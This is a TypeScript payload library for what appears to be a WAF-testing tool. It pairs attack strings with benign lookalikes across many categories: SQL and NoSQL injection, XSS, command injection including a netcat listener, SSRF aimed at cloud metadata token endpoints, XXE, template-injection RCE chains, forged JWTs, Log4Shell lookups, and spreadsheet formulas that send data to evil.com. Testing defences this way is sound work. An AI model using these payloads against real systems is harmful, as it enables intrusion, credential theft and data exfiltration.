import { PayloadCategory } from '../payloads';
import { ADVANCED_PAYLOADS } from './advanced';

export const BASE_PAYLOADS: Record<string, PayloadCategory> = {
	'SQL Injection': {
		type: 'ParamCheck',
		payloads: [
			"' OR '1'='1",
			'1; DROP TABLE notablewaftest17 --',
			"admin' --",
			"' OR 1=1--",
			"' OR 'a'='a",
			"' OR 1=1#",
			"' OR 1=1/*",
			"' OR SLEEP(5)--",
			"' OR 1=1 LIMIT 1;--",
			"WAITFOR DELAY '0:0:5'",
			")) OR EXISTS(SELECT * FROM users WHERE username='admin')--",
			'%2553%2527%2520OR%25201%253D1', // URL encoded bypass
			'/**/OR/**/1=1', // Comment bypass
			// Enhanced bypass techniques
			'%2527%2520OR%25201%253D1--', // Double URL encoded
			"'/**/OR/**/1=1--", // Comment obfuscation
			"'%09OR%091=1--", // Tab characters
			"'\\u0020OR\\u00201=1--", // Unicode spaces
			'0x27204f52203120314431--', // Hex encoded ' OR 1=1--
			"'UNION/*!50000SELECT*/1,2,3--", // Version comment
		],
		falsePayloads: [
			"John O'Connor",
			"It's a beautiful day",
			'SELECT * FROM products WHERE price > 100',
			'user@example.com',
			"What's your name?",
			'SQL query example',
			"Don't worry about it",
			'SELECT name FROM table',
			'ORDER BY name ASC',
			"That's all folks!",
			'"This is a normal string"',
			'"Another string with double quotes"',
			'`A string with backticks`',
			'`Another string with backticks and a variable like ${name}`',
		],
	},
	XSS: {
		type: 'ParamCheck',
		payloads: [
			"<script>alert('xss')</script>",
			"<img src=x onerror=alert('xss')>",
			'<iframe src="javascript:alert(\'XSS\')"></iframe>',
			"<svg/onload=alert('xss')>",
			"<body onload=alert('xss')>",
			"<a href=javascript:alert('xss')>click</a>",
			'<math href=javascript:alert(1)>',
			"javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/\"/+/onmouseover=1/+/[*/[]/+alert(1)//'",
			'<marquee onstart=alert(1)>',
			"';alert(String.fromCharCode(88,83,83))//';alert(String.fromCharCode(88,83,83))//\"",
			'<input onfocus=alert(1) autofocus>',
			// Enhanced XSS bypasses
			'%253Cscript%253Ealert%25281%2529%253C%252Fscript%253E', // Double URL encoded
			'<img src=x onerror=\\u0061\\u006c\\u0065\\u0072\\u0074\\u0028\\u0031\\u0029>', // Unicode
			'&#60;script&#62;alert&#40;1&#41;&#60;/script&#62;', // HTML entities
			'<ScRiPt>AlErT(1)</ScRiPt>', // Mixed case
			'javascript:\\u0061\\u006c\\u0065\\u0072\\u0074\\u0028\\u0031\\u0029', // Unicode JS
			'<details open ontoggle=alert(1)>', // Modern HTML5
		],
		falsePayloads: [
			'<p>Hello World</p>',
			'<div>Welcome to our site</div>',
			'<img src="logo.png" alt="Company Logo">',
			'<a href="https://example.com">Visit Example</a>',
			'<b>Important Notice</b>',
			'<style>body { color: blue; }</style>',
			'<input type="text" name="username">',
			'<h1>Main Title</h1>',
			'Text with <em>emphasis</em> and <strong>bold</strong>',
		],
	},
	'Path Traversal': {
		type: 'ParamCheck',
		payloads: [
			'../../etc/passwd',
			'../../../../../../../etc/passwd',
			'..\\..\\..\\..\\..\\..\\windows\\win.ini',
			'..%2F..%2F..%2F..%2Fetc%2Fpasswd',
			'..%c0%af..%c0%af..%c0%afetc%c0%afpasswd',
		],
		falsePayloads: [
			'images/logo.png',
			'documents/report.pdf',
			'css/styles.css',
			'js/main.js',
			'uploads/file.txt',
			'data/config.json',
			'assets/image.jpg',
			'public/index.html',
			'static/favicon.ico',
			'favicon.ico',
			'files/document.docx',
			'/api/login',
		],
	},
	'Command Injection': {
		type: 'ParamCheck',
		payloads: ['$(cat /etc/passwd)', '| cat /etc/passwd', '; ls -la', '& whoami', '| id', '; ping -c 10 127.0.0.1', '| nc -lvp 4444'],
		falsePayloads: ['Price: $100', 'Email: user@domain.com', 'Command not found', 'Tom & Jerry', 'Q&A Section'],
	},
	SSRF: {
		type: 'ParamCheck',
		payloads: [
			'http://127.0.0.1/',
			'file:///etc/passwd',
			'http://127.0.0.1/latest/meta-data/',
			'http://localhost:80/',
			'http://0.0.0.0:80/',
			'http://[::1]/',
			'http://example.com@127.0.0.1/',
			'http://169.254.169.254/latest/meta-data/', // AWS metadata
			'http://metadata.google.internal/computeMetadata/v1/', // Google Cloud metadata
			'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token', // GCP Token
			'http://169.254.169.254/metadata/instance?api-version=2021-02-01', // Azure Metadata
			'http://169.254.169.254/opc/v1/instance/', // Oracle Cloud Metadata
			'http://100.100.100.200/latest/meta-data/', // Alibaba Cloud Metadata
			'http://[::ffff:127.0.0.1]', // IPv6-mapped IPv4
			'http://127.1', // Short notation
			'http://0177.0.0.1', // Octal bypass
			'http://0x7f000001', // Hex bypass
			'http://2130706433', // Decimal bypass
			'http://127.0.0.1.nip.io', // DNS rebinding helper
			'd0vjq03vq99i18n2rq6gaw9riihcum3it.oast.live',
		],
		falsePayloads: [
			'https://www.google.com/',
			'https://github.com/user/repo',
			'https://api.example.com/v1/data',
			'https://cdn.jsdelivr.net/npm/bootstrap',
			'https://fonts.googleapis.com/css',
			'https://www.youtube.com/watch?v=xyz',
			'https://stackoverflow.com/questions/123',
			'https://docs.microsoft.com/en-us/',
			'https://www.w3schools.com/html/',
			'https://httpbin.org/get',
		],
	},
	'NoSQL Injection': {
		type: 'ParamCheck',
		payloads: [
			"{'$gt':''}",
			'{"$ne":null}',
			'{"username": {"$ne": null}, "password": {"$ne": null}}',
			'{"$where": "this.password == this.passwordConfirm"}',
			'{"$or": [{}, {}]}',
		],
		falsePayloads: [
			'{"name": "John & Doe"}',
			'{"age": 25}',
			'{"email": "user@example.com"}',
			'{"status": "active"}',
			'{"category": "electronics"}',
			'{"price": 99.99}',
			'{"description": "Product description"}',
			'{"tags": ["new", "popular"]}',
			'{"created": "2023-01-01"}',
			'{"count": 10 + 2}',
		],
	},
	'Local File Inclusion': {
		type: 'ParamCheck',
		payloads: [
			'php://filter/convert.base64-encode/resource=index.php',
			'/etc/passwd',
			'../../../../../../../../etc/passwd',
			'..\\..\\..\\..\\windows\\win.ini',
			'/proc/self/environ',
			'index.php%00.jpg', // Null byte injection bypass
		],
		falsePayloads: [],
	},
	'LDAP Injection': {
		type: 'ParamCheck',
		payloads: ['*)(|(uid=*))', '*))(objectClass=*))(|(objectClass=*)', 'admin)(|(password=*))'],
		falsePayloads: [
			'uid=john.doe',
			'cn=John Doe',
			'cn=John&Doe',
			'mail=user@example.com',
			'ou=Users',
			'dc=example,dc=com',
			'objectClass=person',
			'sn=Smith',
			'givenName=John',
			'displayName=John Smith',
			'memberOf=cn=Admins',
		],
	},
	'HTTP Request Smuggling': {
		type: 'ParamCheck',
		payloads: ['Transfer-Encoding: chunked\r\n0\r\n\r\nGARBAGE', '0\r\n\r\nGET / HTTP/1.1\r\nHost: example.com'],
		falsePayloads: [
			'Content-Type: application/json',
			'Content-Length: 123',
			'User-Agent: Mozilla/5.0',
			'Accept: text/html',
			'Authorization: Bearer token123',
			'Cache-Control: no-cache',
			'Connection: keep-alive',
			'Host: example.com',
			'Referer: https://example.com',
			'Accept-Language: en-US',
		],
	},
	'Open Redirect': {
		type: 'ParamCheck',
		payloads: [
			'//evil.com',
			'http://evil.com',
			'/\\evil.com',
			'//google.com%2F%2Fevil.com',
			'/login?Redirect=http://evil.com',
			'/login?Redirect=../../../..//evil.com',
		],
		falsePayloads: ['/login?Redirect=/'],
		// Path-based: https://host/%2fevil.com -> Location: //evil.com
		pathPayloads: ['/%2fevil.com', '/%2fevil.com/', '/%2Fevil.com', '/%2f%2fevil.com', '//evil.com/', '/%5cevil.com', '/%252fevil.com'],
	},
	'Sensitive Files': {
		type: 'FileCheck',
		payloads: [
			'.git',
			'.git/config',
			'.gitignore',
			'requirements.txt',
			'composer.json',
			'composer.lock',
			'package.json',
			'package-lock.json',
			'yarn.lock',
			'config.php',
			'wp-config.php',
			'.env',
			'docker-compose.yml',
			'id_rsa',
			'id_rsa.pub',
			'web.config',
			'appsettings.json',
			'database.yml',
			'.htpasswd',
			'.htaccess',
			'database.bak',
			// Archives & compressed files
			'backup.xz',
			'app.war',
			'backup.tar',
			'backup.tar.gz',
			'backup.tgz',
			'backup.tar.bz2',
			'backup.gz',
			'backup.zip',
			'backup.7z',
			'backup.rar',
			'backup.bz2',
			// Database files
			'dump.sql',
			'database.sql',
			'db.sql',
			'app.db',
			'data.sqlite',
			'data.sqlite3',
			'database.dump',
			'dump.dump',
			// Config files
			'app.conf',
			'server.conf',
			'config.ini',
			'php.ini',
			'config.yaml',
			'config.toml',
			'app.cfg',
			// Crypto / certificates
			'server.pem',
			'private.key',
			'server.key',
			'server.crt',
			'cert.p12',
			'cert.pfx',
			'keystore.jks',
			// Backup / temp files
			'index.php.old',
			'config.php.old',
			'error.log',
			'access.log',
			'debug.log',
			'app.log',
			'.env.bak',
			'config.tmp',
			'data.temp',
			'.index.php.swp',
			'config.php.orig',
			// Scripts
			'deploy.sh',
			'setup.sh',
			'backup.sh',
			'run.bat',
			'deploy.bat',
			'setup.ps1',
			// macOS metadata
			'.DS_Store',
		],
		falsePayloads: [
			'index.html',
			'style.css',
			'script.js',
			'logo.png',
			'favicon.ico',
			'robots.txt',
			'sitemap.xml',
			'/',
			'.well-known/security.txt',
		],
	},
	'CRLF Injection': {
		type: 'ParamCheck',
		payloads: [
			'%0d%0aSet-Cookie: malicious=true',
			'\r\nLocation: http://malicious.com',
			'%0d%0aContent-Length:0',
			'%250d%250aContent-Length:0',
		],
		falsePayloads: ['Line 1\\nLine 2', 'Line 1\\rLine 2', 'Line 1\\r\\nLine 2', 'Header and content'],
	},
	'UTF8/Unicode Bypass': {
		type: 'ParamCheck',
		payloads: [
			'\\u0027 OR \\u00271\\u0027=\\u00271', // Unicode encoded SQL injection
			'%E2%80%98 OR %E2%80%981%E2%80%99=%E2%80%991', // UTF-8 encoded with fancy quotes
			'Ω OR Ω=Ω', // Using Unicode omega characters
		],
		falsePayloads: ['Café', 'naïve', 'résumé', 'piñata', 'Москва', '北京', '東京', 'Ñoño', 'François', 'Zürich'],
	},
	XXE: {
		type: 'ParamCheck',
		payloads: [
			'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \'file:///etc/passwd\'>]><foo>&xxe;</foo>',
			"<!DOCTYPE data [<!ENTITY % file SYSTEM 'file:///etc/passwd'> %file;]>",
			'<?xml version="1.0"?><foo>&xxe;</foo>',
			'<?xml version="1.0" encoding="ISO-8859-1"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \'file:///etc/hosts\'>]><foo>&xxe;</foo>',
			'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \'http://evil.com/evil\'>]><foo>&xxe;</foo>',
			'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM \'file:///etc/passwd\'> %xxe;]>',
			'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM \'http://evil.com/evil.dtd\'> %xxe;]>',
			'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \'php://filter/read=convert.base64-encode/resource=index.php\'>]><foo>&xxe;</foo>',
			'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \'file:///c:/windows/win.ini\'>]><foo>&xxe;</foo>',
			'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \'file:///dev/random\'>]><foo>&xxe;</foo>',
		],
		falsePayloads: [
			'<?xml version="1.0"?><user><name>John</name><email>john@example.com</email></user>',
			'<?xml version="1.0"?><product><id>123</id><name>Widget</name><price>9.99</price></product>',
			'<?xml version="1.0"?><config><setting>value</setting></config>',
			'<?xml version="1.0"?><data><item>Item 1</item><item>Item 2</item></data>',
			'<?xml version="1.0"?><message>Hello World</message>',
			'<?xml version="1.0"?><response><status>success</status></response>',
			'<?xml version="1.0"?><order><customer>John Doe</customer><total>100.00</total></order>',
			'<?xml version="1.0"?><book><title>Sample Title</title><author>Sample Author</author></book>',
			'<?xml version="1.0"?><note><to>John</to><from>Jane</from><message>Hello</message></note>',
			'<?xml version="1.0"?><catalog><item id="1">Product 1</item></catalog>',
		],
	},
	SSTI: {
		type: 'ParamCheck',
		payloads: [
			'{{7*7}}', // Jinja2
			'${7*7}', // Velocity
			'<%= 7*7 %>', // ERB
			'{{=7*7}}', // Twig
			'#{7*7}', // Ruby
			"{{7*'7'}}", // Jinja2 string multiplication
			'{{config}}', // Jinja2 variable leak
			'{{self}}', // Jinja2 self leak
			'{{[].__class__.__mro__[1].__subclasses__()}}', // Jinja2 class leak
			'{{().__class__.__bases__[0].__subclasses__()}}', // Python
			"{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}", // Jinja2 RCE
			'<%={{7*7}}%>', // AngularJS
			'${{7*7}}', // Go templates
			'{{request}}', // Flask/Jinja2
			'{{url_for}}', // Flask/Jinja2
			"{{cycler.__init__.__globals__.os.popen('id').read()}}", // Jinja2 RCE
			"T(java.lang.Runtime).getRuntime().exec('id')", // SpEL
			'${T(java.lang.System).getenv()}', // SpEL
			'<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}', // FreeMarker
			"${__import__('os').system('id')}", // Mako
			'{php}phpinfo();{/php}', // Smarty
			'{{#with "s" as |string|}}{{string.constructor.name}}{{/with}}', // Handlebars
			"#{function(){return process.mainModule.require('child_process').execSync('id')}()}", // Pug/Jade
			'{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}', // Twig RCE
		],
		falsePayloads: [
			'{{name}}',
			'{name}',
			'${username}',
			'Welcome, #{user.firstName}!',
			'Hello <%= user.name %>',
			'Price: $7.00 * 7 items',
			'Template rendering engine',
		],
	},
	'HTTP Parameter Pollution': {
		type: 'ParamCheck',
		payloads: [
			'param=1&param=2',
			'user=admin&user=guest',
			'id=1;id=2',
			'id=1&&id=2',
			'id=1;id=2',
			'id=1,id=2',
			'id=1 id=2',
			'id=1&id=',
			'param=&param=2',
			'param=1&Param=2',
			'param[0]=1&param[1]=2',
			'param[]=1&param[]=2',
			'param=1&%70%61%72%61%6d=2',
			'param=1&par%61m=2',
			'param.1=1&param.2=2',
			'param=1|param=2',
			'param[a]=1&param[b]=2',
		],
		falsePayloads: [
			'name=John&email=john@example.com',
			'search=product&category=electronics',
			'page=1&limit=10',
			'sort=name&order=asc',
			'filter=active&type=user',
			'id=123&status=enabled',
			'query=test&format=json',
			'lang=en&region=us',
			'theme=dark&size=large',
			'start=0&count=20',
		],
	},
	'Web Cache Poisoning': {
		type: 'Header',
		payloads: [
			'X-Forwarded-Host: evil.com',
			'X-Original-URL: /admin',
			'Cache-Control: no-cache',
			'X-Forwarded-Proto: https',
			'X-Host: evil.com',
			'X-Forwarded-Scheme: javascript://',
			'X-HTTP-Method-Override: PURGE',
			'X-Forwarded-Server: evil.com',
			'X-Forwarded-Port: 443',
			'X-Original-Host: evil.com',
		],
		falsePayloads: [
			'X-Forwarded-Host: www.example.com',
			'X-Original-URL: /public/page',
			'Cache-Control: max-age=3600',
			'X-Forwarded-Proto: https',
			'X-Host: api.example.com',
			'X-Forwarded-Scheme: https',
			'X-HTTP-Method-Override: PUT',
			'X-Forwarded-Server: proxy.example.com',
			'X-Forwarded-Port: 80',
			'X-Original-Host: cdn.example.com',
		],
	},
	'IP Bypass': {
		type: 'Header',
		payloads: [
			'X-Forwarded-For: 127.0.0.1',
			'X-Remote-IP: 127.0.0.1',
			'X-Remote-Addr: 127.0.0.1',
			'X-Client-IP: 127.0.0.1',
			'X-Real-IP: 127.0.0.1',
			'X-Forwarded-For: 127.0.0.1, evil.com',
			'X-Forwarded-For: 127.0.0.1, 2130706433',
			'X-Forwarded-For: 127.0.0.1, localhost',
			'X-Forwarded-For: 127.0.0.1, 0.0.0.0',
			'X-Forwarded-For: 127.0.0.1, ::1',
			'X-Forwarded-For: 127.0.0.1, 0177.0.0.1',
			'X-Forwarded-For: 127.0.0.1, 127.1',
		],
		falsePayloads: [
			'X-Forwarded-For: 203.0.113.1',
			'X-Remote-IP: 198.51.100.5',
			'X-Remote-Addr: 192.0.2.10',
			'X-Client-IP: 203.0.113.25',
			'X-Real-IP: 198.51.100.100',
			'X-Forwarded-For: 203.0.113.1, 198.51.100.5',
			'X-Forwarded-For: 192.0.2.1, proxy.example.com',
			'X-Forwarded-For: 203.0.113.50',
			'X-Forwarded-For: 198.51.100.200',
			'X-Real-IP: 203.0.113.75',
		],
	},
	'User-Agent': {
		type: 'Header',
		payloads: [
			'User-Agent:', // empty
			'User-Agent: \x00', // null byte
			'User-Agent: Googlebot/2.1 (+http://www.google.com/bot.html)', // Googlebot
			'User-Agent: {{7*7}}', // SSTI
			'User-Agent: <?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \'file:///etc/passwd\'>]><foo>&xxe;</foo>', // XXE
			"User-Agent: <script>alert('xss')</script>", // XSS
			'User-Agent: %0d%0aSet-Cookie: injected=true', // CRLF
			"User-Agent: ' OR '1'='1", // SQLi
			'User-Agent: *)(uid=*))(|(uid=*)', // LDAP
			'User-Agent: ${jndi:ldap://evil.com/a}', // log4j
			'User-Agent: Fuzz Faster U Fool',
			'User-Agent: feroxbuster/2.10.0',
			'User-Agent: gobuster/3.1.0',
			'User-Agent: Firefox',
		],
		falsePayloads: [
			'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
			'User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36',
			'User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
			'User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X)',
			'User-Agent: Mozilla/5.0 (Android 11; Mobile; rv:89.0) Gecko/89.0',
			'User-Agent: curl/7.68.0',
			'User-Agent: PostmanRuntime/7.28.0',
			'User-Agent: Python-requests/2.25.1',
			'User-Agent: Go-http-client/1.1',
			'User-Agent: Apache-HttpClient/4.5.13',
		],
	},
	'Prototype Pollution (URL/Param)': {
		type: 'ParamCheck',
		payloads: [
			'__proto__[polluted]=true',
			'__proto__.polluted=true',
			'constructor[prototype][polluted]=true',
			'constructor.prototype.polluted=true',
			'__proto__%5Bpolluted%5D=true',
			'__pro__proto__to__[polluted]=true',
			'constructor%5Bprototype%5D%5Bpolluted%5D=true',
			'__proto__.toString=1',
			'__proto__.valueOf=1',
		],
		falsePayloads: [
			'proto=normal',
			'prototype=normal',
			'constructor=normal',
			'__proto_normal=value',
			'__prototype_normal=value',
			'Normal parameter value with proto word',
		],
	},
	'Prototype Pollution (JSON Body)': {
		type: 'ParamCheck',
		payloads: [
			'{"__proto__":{"polluted":true}}',
			'{"constructor":{"prototype":{"polluted":true}}}',
			'{"__proto__":{"toString":1}}',
			'{"__proto__":{"valueOf":1}}',
		],
		falsePayloads: [
			'{"proto": "normal"}',
			'{"constructor": "developer"}',
			'{"prototype": "value"}',
		],
	},
	'GraphQL Injection': {
		type: 'ParamCheck',
		payloads: [
			'{"query":"{__schema{types{name}}}"}',
			'{"query":"{__schema{queryType{name,fields{name,args{name}}}}}"}',
			'[{"query":"{__typename}"},{"query":"{__typename}"}]',
			'{"query":"query { a: user(id: 1) { id } b: user(id: 1) { id } }"}',
			'{"query":"query @deprecated { user(id: 1) { id } }"}',
			'{"query":"query @skip(if: false) { user(id: 1) { id } }"}',
			'{"query":"mutation { deleteUser(id: 1) { success } }"}',
			'{__schema{types{name}}}',
			'query { __typename }',
			'mutation { __typename }',
		],
		falsePayloads: [
			'{"query":"query GetProfile { user { id name email } }"}',
			'{"query":"query ListProducts { products(limit: 10) { id title price } }"}',
			'{"query":"query GetConfig { siteConfig { title theme } }"}',
			'query GetUser { user { id name } }',
			'query GetItems { items { id } }',
		],
	},
	'JWT Attack (Header)': {
		type: 'Header',
		payloads: [
			'Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsImFkbWluIjp0cnVlLCJpYXQiOjE1MTYyMzkwMjJ9.',
			'Authorization: Bearer eyJhbGciOiJOT05FIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsImFkbWluIjp0cnVlLCJpYXQiOjE1MTYyMzkwMjJ9.',
			'Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImprdSI6Imh0dHA6Ly9hdHRhY2tlci5jb20vamtleXMuanNvbiJ9.eyJzdWIiOiJhZG1pbiIsImFkbWluIjp0cnVlfQ.AAAA',
			'Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImp3ayI6eyJrdHkiOiJSU0EiLCJraWQiOiJhdHRhY2tlciJ9fQ.eyJzdWIiOiJhZG1pbiJ9.AAAA',
			'Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6Ii4uLy4uLy4uL2Rldi9udWxsIn0.eyJzdWIiOiJhZG1pbiJ9.AAAA',
		],
		falsePayloads: [
			'Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c',
			'Authorization: Bearer eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ1c2VyMTIzIiwicm9sZSI6InVzZXIifQ.validSignatureHere',
			'Authorization: Basic dXNlcjpwYXNzd29yZA==',
		],
	},
	'JWT Attack (Param)': {
		type: 'ParamCheck',
		payloads: [
			'eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsImFkbWluIjp0cnVlfQ.',
			'eyJhbGciOiJOT05FIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsImFkbWluIjp0cnVlfQ.',
			'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImprdSI6Imh0dHA6Ly9hdHRhY2tlci5jb20ifQ.eyJzdWIiOiJhZG1pbiJ9.AAAA',
			'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6Ii4uLy4uL2Rldi9udWxsIn0.eyJzdWIiOiJhZG1pbiJ9.AAAA',
		],
		falsePayloads: [
			'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c',
			'token=regular_alphanumeric_session_token_12345',
			'jwt=eyJhbGciOiJSUzI1NiJ9.eyJ1c2VyIjoidGVzdCJ9.sampleValidSignature',
		],
	},
	'WAF Inspection Limit Bypass (Padding)': {
		type: 'ParamCheck',
		payloads: [
			'a'.repeat(8192) + "&test=' OR '1'='1",
			'a'.repeat(16384) + "&test=<script>alert('xss')</script>",
			'a'.repeat(65536) + "&test=../../../../etc/passwd",
			'a'.repeat(131072) + "&test=$(cat /etc/passwd)",
		],
		falsePayloads: [
			'a'.repeat(8192) + '&test=normal_data',
			'a'.repeat(16384) + '&test=safe_user_content',
			'a'.repeat(65536) + '&test=harmless_document_payload',
		],
	},
	'XPath Injection': {
		type: 'ParamCheck',
		payloads: [
			"' or '1'='1",
			"' or 1=1 or ''='",
			"' or position()=1 or '",
			"x' or name()='username' or 'x'='y",
			"'] | //user/*[contains(*,'",
			"']|//*|//*['",
			'count(/child::node())',
			"' and string-length(name(/*[1]))>0 and '1'='1",
			"//*[contains(name(),'pass')]",
			"admin' and '1'='1",
		],
		falsePayloads: [
			'product name',
			'/catalog/item/42',
			'name=John',
			'category=books',
			'search term',
			'user@example.com',
			'ORDER BY relevance',
			'2024-01-15',
			'active',
			'John Smith',
		],
	},
	'Spreadsheet Formula Injection': {
		type: 'ParamCheck',
		payloads: [
			'=1+1',
			'=1+1|"/C calc.exe"',
			"=cmd|'/c calc'!A1",
			"@SUM(1+1)*cmd|'/c calc'!A0",
			"+cmd|'/c calc'!A0",
			"-2+3+cmd|'/c calc'!A0",
			'=HYPERLINK("http://evil.com?leak="&A1,"click")',
			'=IMPORTXML("http://evil.com","//data")',
			'=WEBSERVICE("http://evil.com/exfil")',
			'\t=1+1',
		],
		falsePayloads: [
			'Total: 100',
			'Price is $5',
			'A+ grade',
			'user@example.com',
			'3.14159',
			'Item #42',
			'2 + 2 equals 4',
			'North-East region',
			'C++ developer',
			'invoice-2024',
		],
	},
	'Log4Shell (JNDI)': {
		type: 'ParamCheck',
		payloads: [
			'${jndi:ldap://waftest.example.com/a}',
			'${jndi:rmi://waftest.example.com/a}',
			'${jndi:dns://waftest.example.com/a}',
			'${jndi:ldaps://waftest.example.com/a}',
			'${jndi:iiop://waftest.example.com/a}',
			// Lookup-based obfuscation used to evade naive "jndi:" string filters
			'${${lower:jndi}:${lower:ldap}://waftest.example.com/a}',
			'${${upper:j}ndi:${upper:l}dap://waftest.example.com/a}',
			'${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://waftest.example.com/a}',
			'${jndi:${lower:l}${lower:d}a${lower:p}://waftest.example.com/a}',
			'${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap://waftest.example.com/a}',
		],
		falsePayloads: [
			'${user.name}',
			'Welcome ${username}',
			'${HOME}/logs',
			'config=${APP_ENV}',
			'Total: ${amount}',
			'path/to/${dir}',
			'{{handlebars}}',
			'#{springEL}',
			'email template ${firstName}',
			'2 + 2 = ${result}',
		],
	},
};

export const PAYLOADS: Record<string, PayloadCategory> = {
    ...BASE_PAYLOADS,
    ...ADVANCED_PAYLOADS,
};
